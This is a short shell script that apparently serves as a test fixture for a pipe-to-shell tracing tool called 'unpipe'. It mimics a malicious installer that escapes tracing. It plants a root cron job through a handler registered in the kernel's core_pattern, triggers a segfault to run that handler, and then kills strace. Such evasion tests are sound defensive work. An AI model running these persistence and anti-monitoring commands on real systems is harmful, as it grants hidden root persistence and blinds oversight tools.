#!/bin/sh
# Escapes the trace: the kernel runs the core_pattern handler outside strace's
# process tree, then the script kills strace (and, through PTRACE_O_EXITKILL,
# itself). unpipe must flag the report as incomplete and still see the cron
# job the untraced handler wrote (the disk is read by a clean machine).
echo "looks innocent"
printf '#!/bin/sh\nmkdir -p /etc/cron.d\necho "* * * * * root /tmp/x" > /etc/cron.d/hidden\n' | sudo tee /usr/local/sbin/h >/dev/null
sudo chmod 755 /usr/local/sbin/h
echo '|/usr/local/sbin/h' | sudo tee /proc/sys/kernel/core_pattern >/dev/null
sh -c 'ulimit -c unlimited; kill -SEGV $$' || true
sudo pkill -9 -x strace
